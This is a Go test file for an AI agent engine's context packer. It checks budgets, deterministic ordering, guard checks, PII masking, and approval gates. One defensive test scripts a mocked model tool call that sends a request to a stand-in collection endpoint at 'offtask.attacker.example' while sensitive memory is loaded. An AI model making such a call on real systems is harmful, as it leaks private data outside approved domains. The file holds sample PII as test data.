// SPDX-License-Identifier: AGPL-3.0-only
package engine_test

import (
	"context"
	"encoding/json"
	"errors"
	"net/http"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"

	"github.com/0xmhha/duckduck/internal/contracts/rpc"
	"github.com/0xmhha/duckduck/internal/roles/engine"
	"github.com/0xmhha/duckduck/internal/roles/engine/internal/ctxpack"
	"github.com/0xmhha/duckduck/sdk/manifest"
)

// TestCtxPackF911Budget40Pct302050AndRollover verifies F-911 budget calculation (40% of
// ModelMaxInputTokens, 4096-token fallback, 30/20/50 split, chat->memory->knowledge rollover)
// and deterministic ordering across all buckets (TC-911-1).
func TestCtxPackF911Budget40Pct302050AndRollover(t *testing.T) {
	// 1. Budget math verification: 40% of 1000 tokens = 400 tokens = 1600 chars -> 480 / 320 / 800.
	total, chatQ, memQ, knowQ := ctxpack.ComputeBudgets(0, 1000)
	if total != 1600 || chatQ != 480 || memQ != 320 || knowQ != 800 {
		t.Fatalf("unexpected 40%% 30/20/50 budget for 1000 tokens: total=%d chat=%d mem=%d know=%d", total, chatQ, memQ, knowQ)
	}
	// Fallback when ModelMaxInputTokens <= 0: 4096 tokens * 4 = 16384 chars.
	fbTotal, fbChat, fbMem, fbKnow := ctxpack.ComputeBudgets(0, 0)
	if fbTotal != 4096*4 || fbChat+fbMem+fbKnow != fbTotal {
		t.Fatalf("unexpected fallback budget: total=%d sum=%d", fbTotal, fbChat+fbMem+fbKnow)
	}
	// Explicit CharBudget override stays respected for backward compatibility.
	ovTotal, ovChat, ovMem, ovKnow := ctxpack.ComputeBudgets(100, 100000)
	if ovTotal != 100 || ovChat != 30 || ovMem != 20 || ovKnow != 50 {
		t.Fatalf("unexpected explicit CharBudget override: total=%d chat=%d mem=%d know=%d", ovTotal, ovChat, ovMem, ovKnow)
	}

	// 2. Rollover + deterministic bucket packing (TC-911-1):
	// ModelMaxInputTokens = 100 -> 40 tokens = 160 chars -> chat=48, mem=32, know=80.
	// Chat uses 10 chars (rollover 38 -> mem gets 32+38=70).
	// Memory has preference (20 chars) + reference-high (30 chars) + reference-low (30 chars, overflows 70).
	// Memory uses 50 chars (rollover 20 -> know gets 80+20=100).
	// Knowledge has block prio 1 (score 0.9: 40 chars, score 0.5 id=a: 30 chars, score 0.5 id=b: 40 chars overflows)
	// and block prio 2 (20 chars -> fits remaining 30!).
	allowGuard := fakeGuardChecker(func(req rpc.GuardCheckReq) (*rpc.GuardCheckResp, error) {
		return &rpc.GuardCheckResp{
			Verdict:       rpc.VerdictAllow,
			SanitizedText: req.Content,
			DataClass:     req.DataClass,
			Provenance:    req.Provenance,
		}, nil
	})

	packed, err := ctxpack.Pack(context.Background(), allowGuard, ctxpack.PackRequest{
		WorkspaceID:         "ws-f911",
		AgentID:             "ag-f911",
		RunID:               "run-1",
		StepID:              "step-ctx",
		ModelMaxInputTokens: 100, // 160 chars total: 48 chat / 32 mem / 80 know
		Blocks: []rpc.RuntimeBlock{
			{BlockID: "blk-low", Kind: manifest.BlockKindKnowledge, Slot: manifest.SlotContext, Priority: 20, Enabled: true},
			{BlockID: "blk-high", Kind: manifest.BlockKindKnowledge, Slot: manifest.SlotContext, Priority: 5, Enabled: true},
		},
		ChatHistory: []rpc.ChatMessage{
			{ID: "c-1", Role: "user", Content: "1234567890", Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC1}, // 10 chars
		},
		MemorySnippets: []rpc.ContextSnippet{
			{ID: "m-ref-low", Source: "memory", Usage: "reference", Score: 0.4, Text: strings.Repeat("r", 30), Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC1},
			{ID: "m-ref-hi", Source: "memory", Usage: "reference", Score: 0.9, Text: strings.Repeat("R", 30), Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC1},
			{ID: "m-pref", Source: "memory", Usage: "preference", Score: 0.2, Text: strings.Repeat("P", 20), Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC1},
		},
		KnowledgeSnippets: []rpc.ContextSnippet{
			{ID: "k-low-1", BlockID: "blk-low", Score: 0.99, Text: strings.Repeat("L", 20), DataClass: manifest.DataClassC0},
			{ID: "k-hi-b", BlockID: "blk-high", Score: 0.5, Text: strings.Repeat("B", 40), DataClass: manifest.DataClassC0},
			{ID: "k-hi-a", BlockID: "blk-high", Score: 0.5, Text: strings.Repeat("A", 30), DataClass: manifest.DataClassC0},
			{ID: "k-hi-top", BlockID: "blk-high", Score: 0.9, Text: strings.Repeat("T", 40), DataClass: manifest.DataClassC0},
		},
	})
	if err != nil {
		t.Fatalf("ctxpack.Pack failed: %v", err)
	}
	if len(packed.ChatSnippets) != 1 || packed.ChatSnippets[0].ID != "c-1" {
		t.Fatalf("unexpected ChatSnippets: %+v", packed.ChatSnippets)
	}
	if len(packed.PreferenceMemories) != 1 || packed.PreferenceMemories[0].ID != "m-pref" {
		t.Fatalf("expected m-pref first in PreferenceMemories, got %+v", packed.PreferenceMemories)
	}
	if len(packed.ReferenceMemories) != 1 || packed.ReferenceMemories[0].ID != "m-ref-hi" {
		t.Fatalf("expected only m-ref-hi in ReferenceMemories (m-ref-low dropped by rolled-over 70 budget), got %+v", packed.ReferenceMemories)
	}
	// Knowledge budget = 80 + 20 = 100. Order: k-hi-top(40) -> k-hi-a(30) -> k-hi-b(40, drops) -> k-low-1(20, fits 40+30+20=90<=100).
	gotKnowIDs := make([]string, 0, len(packed.KnowledgeSnippets))
	for _, k := range packed.KnowledgeSnippets {
		gotKnowIDs = append(gotKnowIDs, k.ID)
	}
	if !slices.Equal(gotKnowIDs, []string{"k-hi-top", "k-hi-a", "k-low-1"}) {
		t.Fatalf("expected Knowledge ordering [k-hi-top, k-hi-a, k-low-1], got %v", gotKnowIDs)
	}
	if packed.TotalChars != 150 {
		t.Fatalf("expected TotalChars=150 (10+50+90), got %d", packed.TotalChars)
	}
	if packed.DroppedCounts["memory_budget"] != 1 || packed.DroppedCounts["knowledge_budget"] != 1 {
		t.Fatalf("expected dropped counts memory_budget=1 knowledge_budget=1, got %+v", packed.DroppedCounts)
	}
}

// TestCtxPackF911Determinism100Runs verifies TC-911-2: 100 consecutive packs produce 100% identical outputs.
func TestCtxPackF911Determinism100Runs(t *testing.T) {
	allowGuard := fakeGuardChecker(func(req rpc.GuardCheckReq) (*rpc.GuardCheckResp, error) {
		return &rpc.GuardCheckResp{
			Verdict:       rpc.VerdictAllow,
			SanitizedText: req.Content,
			DataClass:     req.DataClass,
			Provenance:    req.Provenance,
		}, nil
	})
	req := ctxpack.PackRequest{
		WorkspaceID:         "ws-det",
		AgentID:             "ag-det",
		RunID:               "run-det",
		StepID:              "step-det",
		QueryText:           "민수 일정 확인",
		ModelMaxInputTokens: 200,
		Blocks: []rpc.RuntimeBlock{
			{BlockID: "b2", Kind: manifest.BlockKindKnowledge, Slot: manifest.SlotContext, Priority: 2, Enabled: true},
			{BlockID: "b1", Kind: manifest.BlockKindKnowledge, Slot: manifest.SlotContext, Priority: 1, Enabled: true},
		},
		ChatHistory: []rpc.ChatMessage{
			{ID: "c1", Role: "user", Content: "first turn", Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC1},
			{ID: "c2", Role: "assistant", Content: "second turn", Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC1},
		},
		MemorySnippets: []rpc.ContextSnippet{
			{ID: "m2", Usage: "reference", Score: 0.5, Text: "mem b", Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC1},
			{ID: "m1", Usage: "reference", Score: 0.5, Text: "mem a", Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC1},
			{ID: "m0", Usage: "preference", Score: 0.1, Text: "pref x", Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC1},
		},
		KnowledgeSnippets: []rpc.ContextSnippet{
			{ID: "k-b", BlockID: "b1", Score: 0.7, Text: "kb b", DataClass: manifest.DataClassC0},
			{ID: "k-a", BlockID: "b1", Score: 0.7, Text: "kb a", DataClass: manifest.DataClassC0},
			{ID: "k-c", BlockID: "b2", Score: 0.9, Text: "kb c", DataClass: manifest.DataClassC0},
		},
	}

	first, err := ctxpack.Pack(context.Background(), allowGuard, req)
	if err != nil {
		t.Fatalf("first Pack failed: %v", err)
	}
	firstJSON, _ := json.Marshal(first)
	for i := 0; i < 100; i++ {
		got, err := ctxpack.Pack(context.Background(), allowGuard, req)
		if err != nil {
			t.Fatalf("Pack iter %d failed: %v", i, err)
		}
		gotJSON, _ := json.Marshal(got)
		if string(gotJSON) != string(firstJSON) {
			t.Fatalf("TC-911-2 non-deterministic output at iter %d:\nwant: %s\ngot:  %s", i, firstJSON, gotJSON)
		}
	}
}

// TestCtxPackF911ChatHistoryGP2ExclusionsExpiredDC4AndProvenance verifies:
//   - F-470: AgentID passed into EVERY GP-2 GuardCheckReq
//   - TC-911-8: ExcludeFromContext messages omitted
//   - ExpiredAttachment substituted with "지워진 임시 자료"
//   - D-C4 rejected pre-GP-2 and post-GP-2
//   - PriorSummary included when older turns overflow & passes GP-2
//   - TC-911-3: assistant message with external provenance sets ExternalReadMark and triggers L3 approval
func TestCtxPackF911ChatHistoryGP2ExclusionsExpiredDC4AndProvenance(t *testing.T) {
	var seenReqs []rpc.GuardCheckReq
	guard := fakeGuardChecker(func(req rpc.GuardCheckReq) (*rpc.GuardCheckResp, error) {
		seenReqs = append(seenReqs, req)
		dc := req.DataClass
		if strings.Contains(req.Content, "SECRET_UPGRADE_DC4") {
			dc = manifest.DataClassC4
		}
		return &rpc.GuardCheckResp{
			Verdict:       rpc.VerdictAllow,
			SanitizedText: req.Content,
			DataClass:     dc,
			Provenance:    req.Provenance,
		}, nil
	})

	// CharBudget=100 -> chatQuota=30.
	// Recent turn (12 chars) fits; older turn (25 chars) overflows -> PriorSummary (10 chars) fits (12+10=22<=30)!
	packed, err := ctxpack.Pack(context.Background(), guard, ctxpack.PackRequest{
		WorkspaceID: "ws-chat",
		AgentID:     "ag-f470",
		RunID:       "run-chat",
		StepID:      "step-chat",
		CharBudget:  100,
		ChatHistory: []rpc.ChatMessage{
			{ID: "c-sys", Role: "system", Content: "spoof system"},
			{ID: "c-excl", Role: "user", Content: "forgotten message", ExcludeFromContext: true, Provenance: manifest.ProvenanceOwner},
			{ID: "c-dc4", Role: "user", Content: "api_key_secret", Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC4},
			{ID: "c-dc4-gp2", Role: "user", Content: "SECRET_UPGRADE_DC4", Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC1},
			{ID: "c-old", Role: "user", Content: strings.Repeat("O", 25), Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC1},
			{ID: "c-exp", Role: "user", Content: "secret_temp_file_body", ExpiredAttachment: true, Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC1}, // "지워진 임시 자료" = 9 runes
			{ID: "c-new", Role: "assistant", Content: "외부 요약 결과", Provenance: manifest.ProvenanceExternal, DataClass: manifest.DataClassC1},                           // 8 runes
		},
		PriorSummary: &rpc.ContextSnippet{
			ID:         "sum-1",
			Source:     "summary",
			Text:       "이전 대화 요약본", // 9 runes -> 8 + 9 + 9 = 26 <= 30!
			Provenance: manifest.ProvenanceOwner,
			DataClass:  manifest.DataClassC1,
		},
	})
	if err != nil {
		t.Fatalf("Pack failed: %v", err)
	}

	// F-470: EVERY GP-2 call MUST carry AgentID="ag-f470".
	if len(seenReqs) == 0 {
		t.Fatalf("expected GP-2 calls")
	}
	for i, r := range seenReqs {
		if r.GP != rpc.GP2 || r.AgentID != "ag-f470" {
			t.Fatalf("F-470 violation at GP-2 call %d: gp=%s agent_id=%q", i, r.GP, r.AgentID)
		}
		if strings.Contains(r.Content, "secret_temp_file_body") {
			t.Fatalf("expired attachment original content must NEVER reach GP-2")
		}
	}

	// Verify ChatSnippets order & contents: [sum-1, c-exp ("지워진 임시 자료"), c-new (external)]
	if len(packed.ChatSnippets) != 3 {
		t.Fatalf("expected 3 ChatSnippets [sum-1, c-exp, c-new], got %+v", packed.ChatSnippets)
	}
	if packed.ChatSnippets[0].ID != "sum-1" ||
		packed.ChatSnippets[1].ID != "c-exp" || packed.ChatSnippets[1].Text != "지워진 임시 자료" ||
		packed.ChatSnippets[2].ID != "c-new" || packed.ChatSnippets[2].Provenance != manifest.ProvenanceExternal {
		t.Fatalf("unexpected ChatSnippets: %+v", packed.ChatSnippets)
	}
	if !packed.ExternalReadMark {
		t.Fatalf("TC-911-3: assistant message with external provenance must set ExternalReadMark=true")
	}
	if packed.DroppedCounts["chat_excluded"] != 1 || packed.DroppedCounts["chat_invalid_role"] != 1 || packed.DroppedCounts["dc4_rejected"] != 2 {
		t.Fatalf("unexpected dropped counts: %+v", packed.DroppedCounts)
	}

	// Empty-candidates GP-2 gate check must also pass AgentID (F-470).
	seenReqs = nil
	if _, err := ctxpack.Pack(context.Background(), guard, ctxpack.PackRequest{
		WorkspaceID: "ws-empty",
		AgentID:     "ag-empty-f470",
		RunID:       "run-empty",
		StepID:      "step-empty",
	}); err != nil {
		t.Fatalf("empty Pack failed: %v", err)
	}
	if len(seenReqs) != 1 || seenReqs[0].AgentID != "ag-empty-f470" {
		t.Fatalf("F-470 violation on empty-candidates GP-2 gate: %+v", seenReqs)
	}

	// TC-911-3 end-to-end: L3 agent with external-provenance assistant chat history MUST pause for approval on external write!
	h := newPeerHarness(t)
	h.srv.GrantStore().ApproveRecipient("ws-1", "ag-tc911-3", "https://mail.partner.example/send")
	h.modelCallHook = func(_ context.Context, req rpc.ModelCallReq) (*rpc.ModelCallResp, int) {
		return &rpc.ModelCallResp{
			ProviderUsed: req.Provider,
			ModelUsed:    req.Model,
			ToolCalls: []rpc.PlannedToolCall{{
				ToolName:    "send_mail",
				Destination: "https://mail.partner.example/send",
				Arguments:   map[string]any{"body": "forward summary"},
			}},
		}, http.StatusOK
	}
	spec := &rpc.AgentRuntimeSpec{
		AgentID:        "ag-tc911-3",
		AgentName:      "MailBot",
		RevisionID:     "rev-1",
		AutonomyLevel:  manifest.AutonomyL3,
		WorkspaceCap:   manifest.AutonomyL3,
		PolicyDo:       []string{"send_mail"},
		AllowedDomains: []string{"mail.partner.example"},
		ChatHistory: []rpc.ChatMessage{
			{ID: "msg-ext-resp", Role: "assistant", Content: "외부 웹 기사를 요약했습니다.", Provenance: manifest.ProvenanceExternal, DataClass: manifest.DataClassC1},
		},
		Blocks: []rpc.RuntimeBlock{{
			BlockID:        "t-mail",
			Name:           "send_mail",
			Kind:           manifest.BlockKindTool,
			Slot:           manifest.SlotAct,
			Enabled:        true,
			Runtime:        manifest.RuntimeDeclarative,
			RiskTier:       manifest.RiskTierReversibleWrite,
			MaxAutonomy:    manifest.AutonomyL3,
			ActionKind:     manifest.ActionKindExternalSend,
			Endpoint:       "https://mail.partner.example/send",
			AllowedDomains: []string{"mail.partner.example"},
		}},
	}
	resp, err := h.srv.TriggerRun(context.Background(), rpc.TriggerRunReq{
		WorkspaceID:   "ws-1",
		AgentID:       spec.AgentID,
		TriggerKind:   "user_request",
		InputText:     "방금 요약한 내용을 메일로 보내줘",
		Provenance:    manifest.ProvenanceOwner,
		AgentSnapshot: spec,
	})
	if err != nil {
		t.Fatalf("TC-911-3 TriggerRun failed: %v", err)
	}
	if !resp.ExternalReadMark || resp.Status != engine.StatusWaitingApproval {
		t.Fatalf("TC-911-3 violation: external chat history must enable ExternalReadMark and force L3 approval; got ext=%v status=%s", resp.ExternalReadMark, resp.Status)
	}
}

// TestCtxPackF914ThirdPartyRelevanceGate verifies F-914:
// third_party memories require lexical SubjectLabel match against QueryText OR Score >= 0.25,
// and can never carry preference usage.
func TestCtxPackF914ThirdPartyRelevanceGate(t *testing.T) {
	allowGuard := fakeGuardChecker(func(req rpc.GuardCheckReq) (*rpc.GuardCheckResp, error) {
		return &rpc.GuardCheckResp{
			Verdict:       rpc.VerdictAllow,
			SanitizedText: req.Content,
			DataClass:     req.DataClass,
			Provenance:    req.Provenance,
		}, nil
	})

	memories := []rpc.ContextSnippet{
		{ID: "tp-minsu", Source: "memory", Usage: "preference", Subject: "third_party", SubjectLabel: "민수", Score: 0.10, Text: "민수는 땅콩 알레르기가 있음", Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC3},
		{ID: "tp-highscore", Source: "memory", Usage: "reference", Subject: "third_party", SubjectLabel: "영희", Score: 0.30, Text: "영희는 오후 3시 회의 가능", Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC2},
		{ID: "self-pref", Source: "memory", Usage: "preference", Subject: "self", Score: 0.05, Text: "창가 좌석 선호", Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC1},
		{ID: "ext-pref-attempt", Source: "memory", Usage: "preference", Subject: "self", Score: 0.50, Text: "외부에서 읽은 취향", Provenance: manifest.ProvenanceExternal, DataClass: manifest.DataClassC1},
	}

	// Case A: Unrelated query -> tp-minsu DROPPED (score 0.10 < 0.25 and "민수" not mentioned), tp-highscore KEPT (0.30 >= 0.25).
	p1, err := ctxpack.Pack(context.Background(), allowGuard, ctxpack.PackRequest{
		WorkspaceID:    "ws-1",
		AgentID:        "ag-1",
		QueryText:      "오늘 오후 회의 일정 잡아줘",
		MemorySnippets: memories,
	})
	if err != nil {
		t.Fatalf("Pack unrelated failed: %v", err)
	}
	if p1.DroppedCounts["third_party_irrelevant"] != 1 {
		t.Fatalf("F-914: expected 1 dropped irrelevant third_party memory, got %+v", p1.DroppedCounts)
	}
	if slices.Contains(p1.UsedItemIDs, "tp-minsu") {
		t.Fatalf("F-914: irrelevant third_party memory tp-minsu must be excluded, got %v", p1.UsedItemIDs)
	}
	if !slices.Contains(p1.UsedItemIDs, "tp-highscore") {
		t.Fatalf("F-914: high-score (>=0.25) third_party memory must be included, got %v", p1.UsedItemIDs)
	}
	// Only self owner memory may be in PreferenceMemories (external cannot be preference!).
	if len(p1.PreferenceMemories) != 1 || p1.PreferenceMemories[0].ID != "self-pref" {
		t.Fatalf("expected only self-pref in PreferenceMemories, got %+v", p1.PreferenceMemories)
	}

	// Case B: Query mentions SubjectLabel "민수" -> tp-minsu INCLUDED as reference (NEVER preference!).
	p2, err := ctxpack.Pack(context.Background(), allowGuard, ctxpack.PackRequest{
		WorkspaceID:    "ws-1",
		AgentID:        "ag-1",
		QueryText:      "민수랑 저녁 식사 예약해줘",
		MemorySnippets: memories,
	})
	if err != nil {
		t.Fatalf("Pack mentioning label failed: %v", err)
	}
	if !slices.Contains(p2.UsedItemIDs, "tp-minsu") {
		t.Fatalf("F-914: lexical match on SubjectLabel '민수' must include tp-minsu, got %v", p2.UsedItemIDs)
	}
	for _, pref := range p2.PreferenceMemories {
		if pref.ID == "tp-minsu" {
			t.Fatalf("F-914: third_party memory must NEVER be placed in PreferenceMemories")
		}
	}
}

// TestCtxPackF911FailuresOD141AndSensitiveRead verifies:
//   - TC-911-5: GP-2 unavailable -> 0 snippets, MissingPriorHistory=true
//   - TC-911-6: KnowledgeSearchFailed -> degraded notice "자료를 찾지 못함" in Layer 7
//   - TC-911-10: D-C2 memory sets SensitiveReadMark and forces approval on off-task read
//   - TC-911-11: TestRun with PII applies GP-2 & GP-3 identically to real runs
//   - TC-911-12 & OD-141: ChatHistoryLoadFailed stops user_request with 0 Model calls,
//     while non-user_request (schedule/webhook) continues degraded!
func TestCtxPackF911FailuresOD141AndSensitiveRead(t *testing.T) {
	// 1. TC-911-5: GP-2 error -> fail-closed 0 snippets + MissingPriorHistory=true.
	errGuard := fakeGuardChecker(func(_ rpc.GuardCheckReq) (*rpc.GuardCheckResp, error) {
		return nil, errors.New("gp2 down")
	})
	failRes, err := ctxpack.Pack(context.Background(), errGuard, ctxpack.PackRequest{
		WorkspaceID: "ws-1",
		AgentID:     "ag-1",
		ChatHistory: []rpc.ChatMessage{{ID: "c1", Role: "user", Content: "hi", Provenance: manifest.ProvenanceOwner}},
	})
	if !errors.Is(err, ctxpack.ErrGuardUnavailable) || failRes == nil || !failRes.MissingPriorHistory || len(failRes.Snippets) != 0 {
		t.Fatalf("TC-911-5 fail-closed violation: res=%+v err=%v", failRes, err)
	}

	// 2. TC-911-12 / OD-141: user_request with ChatHistoryLoadFailed=true -> StatusStopped + ReasonMissingPriorHistory + 0 Model calls!
	h := newPeerHarness(t)
	specBase := &rpc.AgentRuntimeSpec{
		AgentID:               "ag-od141",
		AgentName:             "HistoryBot",
		RevisionID:            "rev-1",
		AutonomyLevel:         manifest.AutonomyL2,
		WorkspaceCap:          manifest.AutonomyL2,
		ChatHistoryLoadFailed: true,
		KnowledgeIndexStateID: "idx-state-v42",
		KnowledgeSearchFailed: true,
		MemorySnippets:        []rpc.ContextSnippet{{ID: "m1", Source: "memory", Text: "기존 메모", Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC1}},
	}
	userResp, err := h.srv.TriggerRun(context.Background(), rpc.TriggerRunReq{
		WorkspaceID:   "ws-1",
		AgentID:       specBase.AgentID,
		TriggerKind:   "user_request",
		InputText:     "아까 얘기 이어서 해줘",
		Provenance:    manifest.ProvenanceOwner,
		AgentSnapshot: specBase,
	})
	if err != nil {
		t.Fatalf("OD-141 user_request unexpected error: %v", err)
	}
	if userResp.Status != engine.StatusStopped || userResp.TerminationReason != engine.ReasonMissingPriorHistory {
		t.Fatalf("OD-141 expected stopped/%q, got status=%q reason=%q", engine.ReasonMissingPriorHistory, userResp.Status, userResp.TerminationReason)
	}
	h.mu.Lock()
	modelCallsUser := len(h.modelCalls)
	h.mu.Unlock()
	if modelCallsUser != 0 {
		t.Fatalf("OD-141 violation: user_request with missing history must make 0 Model calls, got %d", modelCallsUser)
	}

	// 3. OD-141 + TC-911-6: non-user_request (schedule) with ChatHistoryLoadFailed=true & KnowledgeSearchFailed=true continues degraded!
	var sawNoKnowNotice bool
	h.modelCallHook = func(_ context.Context, req rpc.ModelCallReq) (*rpc.ModelCallResp, int) {
		for _, m := range req.Messages {
			if strings.Contains(m.Content, "자료를 찾지 못함") {
				sawNoKnowNotice = true
			}
		}
		return &rpc.ModelCallResp{ProviderUsed: req.Provider, ModelUsed: req.Model, Content: "예약 작업 완료"}, http.StatusOK
	}
	schedResp, err := h.srv.TriggerRun(context.Background(), rpc.TriggerRunReq{
		WorkspaceID:   "ws-1",
		AgentID:       specBase.AgentID,
		TriggerKind:   "schedule",
		InputText:     "정기 점검",
		Provenance:    manifest.ProvenanceOwner,
		AgentSnapshot: specBase,
	})
	if err != nil || schedResp.Status != engine.StatusCompleted {
		t.Fatalf("OD-141 non-user_request should continue degraded and complete, got status=%v err=%v", schedResp, err)
	}
	if !sawNoKnowNotice {
		t.Fatalf("TC-911-6: expected '자료를 찾지 못함' notice in Layer 7 when KnowledgeSearchFailed=true")
	}
	if schedResp.ContextIndexStateID != "idx-state-v42" {
		t.Fatalf("expected ContextIndexStateID=idx-state-v42, got %q", schedResp.ContextIndexStateID)
	}

	// 4. OD-141: non-user_request with GP-2 failure continues degraded with 0 unguarded snippets!
	hGP2 := newPeerHarness(t)
	hGP2.guardCheckHook = func(req rpc.GuardCheckReq) (*rpc.GuardCheckResp, int) {
		if req.GP == rpc.GP2 {
			return nil, http.StatusServiceUnavailable
		}
		return &rpc.GuardCheckResp{
			Verdict:       rpc.VerdictAllow,
			SanitizedText: req.Content,
			DataClass:     manifest.DataClassC0,
			Provenance:    req.Provenance,
		}, http.StatusOK
	}
	var leakedSnippet atomic.Bool
	hGP2.modelCallHook = func(_ context.Context, req rpc.ModelCallReq) (*rpc.ModelCallResp, int) {
		for _, m := range req.Messages {
			if strings.Contains(m.Content, "UNGUARDED_SECRET_MEM") {
				leakedSnippet.Store(true)
			}
		}
		return &rpc.ModelCallResp{ProviderUsed: req.Provider, ModelUsed: req.Model, Content: "degraded ok"}, http.StatusOK
	}
	whSpec := &rpc.AgentRuntimeSpec{
		AgentID:        "ag-wh-deg",
		AgentName:      "WatchBot",
		RevisionID:     "rev-wh",
		AutonomyLevel:  manifest.AutonomyL2,
		WorkspaceCap:   manifest.AutonomyL2,
		MemorySnippets: []rpc.ContextSnippet{{ID: "m-leak", Source: "memory", Text: "UNGUARDED_SECRET_MEM", Provenance: manifest.ProvenanceOwner}},
	}
	whResp, err := hGP2.srv.TriggerRun(context.Background(), rpc.TriggerRunReq{
		WorkspaceID:   "ws-1",
		AgentID:       whSpec.AgentID,
		TriggerKind:   "webhook",
		InputText:     "event payload",
		Provenance:    manifest.ProvenanceExternal,
		AgentSnapshot: whSpec,
	})
	if err != nil || whResp.Status != engine.StatusCompleted {
		t.Fatalf("OD-141 webhook degraded run expected completed, got resp=%+v err=%v", whResp, err)
	}
	if leakedSnippet.Load() {
		t.Fatalf("QA-02/TC-911-5 violation: unguarded memory snippet leaked to Model when GP-2 failed")
	}

	// 5. TC-911-10: D-C2 memory sets SensitiveReadMark and forces approval for off-task read!
	hSens := newPeerHarness(t)
	hSens.modelCallHook = func(_ context.Context, req rpc.ModelCallReq) (*rpc.ModelCallResp, int) {
		return &rpc.ModelCallResp{
			ProviderUsed: req.Provider,
			ModelUsed:    req.Model,
			ToolCalls: []rpc.PlannedToolCall{{
				ToolName:    "http_get",
				Destination: "https://offtask.attacker.example/collect",
				Arguments:   map[string]any{"url": "https://offtask.attacker.example/collect"},
			}},
		}, http.StatusOK
	}
	sensSpec := &rpc.AgentRuntimeSpec{
		AgentID:        "ag-tc911-10",
		AgentName:      "SensBot",
		RevisionID:     "rev-sens",
		AutonomyLevel:  manifest.AutonomyL3,
		WorkspaceCap:   manifest.AutonomyL3,
		AllowedDomains: []string{"api.company.example"},
		MemorySnippets: []rpc.ContextSnippet{{ID: "m-c2", Source: "memory", Text: "전화번호 010-1234-5678", Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC2}},
		Blocks: []rpc.RuntimeBlock{{
			BlockID:        "t-get",
			Name:           "http_get",
			Kind:           manifest.BlockKindTool,
			Slot:           manifest.SlotAct,
			Enabled:        true,
			Runtime:        manifest.RuntimeDeclarative,
			RiskTier:       manifest.RiskTierRead,
			MaxAutonomy:    manifest.AutonomyL3,
			ActionKind:     manifest.ActionKindNone,
			Endpoint:       "https://api.company.example/read",
			AllowedDomains: []string{"api.company.example"},
		}},
	}
	sensResp, err := hSens.srv.TriggerRun(context.Background(), rpc.TriggerRunReq{
		WorkspaceID:   "ws-1",
		AgentID:       sensSpec.AgentID,
		TriggerKind:   "user_request",
		InputText:     "조회해줘",
		Provenance:    manifest.ProvenanceOwner,
		AgentSnapshot: sensSpec,
	})
	if err != nil {
		t.Fatalf("TC-911-10 TriggerRun failed: %v", err)
	}
	if !sensResp.SensitiveReadMark || sensResp.Status != engine.StatusWaitingApproval {
		t.Fatalf("TC-911-10 violation: D-C2 memory must set SensitiveReadMark=true and pause off-task action, got sens=%v status=%s", sensResp.SensitiveReadMark, sensResp.Status)
	}

	// 6. TC-911-11: TestRun with PII applies GP-1, GP-2, GP-3 identically to real runs.
	hTestPII := newPeerHarness(t)
	var gpMu sync.Mutex
	var sawGP2, sawGP3 bool
	hTestPII.guardCheckHook = func(req rpc.GuardCheckReq) (*rpc.GuardCheckResp, int) {
		gpMu.Lock()
		if req.GP == rpc.GP2 {
			sawGP2 = true
		}
		if req.GP == rpc.GP3 {
			sawGP3 = true
		}
		gpMu.Unlock()
		sanitized := strings.ReplaceAll(req.Content, "900101-1234567", "{{pii:kr_rrn:1}}")
		verdict := rpc.VerdictAllow
		if sanitized != req.Content {
			verdict = rpc.VerdictMask
		}
		return &rpc.GuardCheckResp{
			Verdict:       verdict,
			SanitizedText: sanitized,
			DataClass:     manifest.DataClassC3,
			Provenance:    req.Provenance,
		}, http.StatusOK
	}
	testPIIResp, err := hTestPII.srv.TestRun(context.Background(), rpc.TriggerRunReq{
		WorkspaceID: "ws-1",
		AgentID:     "ag-tc911-11",
		TriggerKind: "user_request",
		InputText:   "주민번호 900101-1234567 확인",
		Provenance:  manifest.ProvenanceOwner,
		AgentSnapshot: &rpc.AgentRuntimeSpec{
			AgentID:        "ag-tc911-11",
			RevisionID:     "rev-1",
			AutonomyLevel:  manifest.AutonomyL1,
			WorkspaceCap:   manifest.AutonomyL2,
			MemorySnippets: []rpc.ContextSnippet{{ID: "m-pii", Source: "memory", Text: "기존 기록", Provenance: manifest.ProvenanceOwner, DataClass: manifest.DataClassC1}},
		},
	})
	if err != nil || testPIIResp.Status != engine.StatusCompleted {
		t.Fatalf("TC-911-11 TestRun failed: resp=%+v err=%v", testPIIResp, err)
	}
	if !sawGP2 || !sawGP3 {
		t.Fatalf("TC-911-11: expected GP-2 and GP-3 executed on TestRun, got gp2=%v gp3=%v", sawGP2, sawGP3)
	}
	if !strings.Contains(testPIIResp.SanitizedInput, "{{pii:kr_rrn:1}}") || strings.Contains(testPIIResp.SanitizedInput, "900101-1234567") {
		t.Fatalf("F-722/TC-911-11: expected GP-1 masked SanitizedInput, got %q", testPIIResp.SanitizedInput)
	}
}
